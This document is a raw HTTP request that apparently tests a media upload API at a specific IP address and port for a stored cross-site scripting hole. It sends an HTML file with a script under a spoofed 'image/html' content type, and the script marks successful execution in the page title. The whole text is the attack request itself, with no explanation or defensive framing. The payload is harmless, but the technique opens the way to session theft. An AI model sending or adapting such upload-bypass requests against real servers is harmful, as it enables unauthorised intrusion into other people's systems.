POST /api/media HTTP/1.1
Host: 20.24.211.216:8081
uuid: 11111111-1111-1111-1111-111111111111
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="mime"

image/html
------b
Content-Disposition: form-data; name="file"; filename="x.html"
Content-Type: image/html

<!doctype html><script>document.title="EXEC_OK@"+location.host</script>
------b--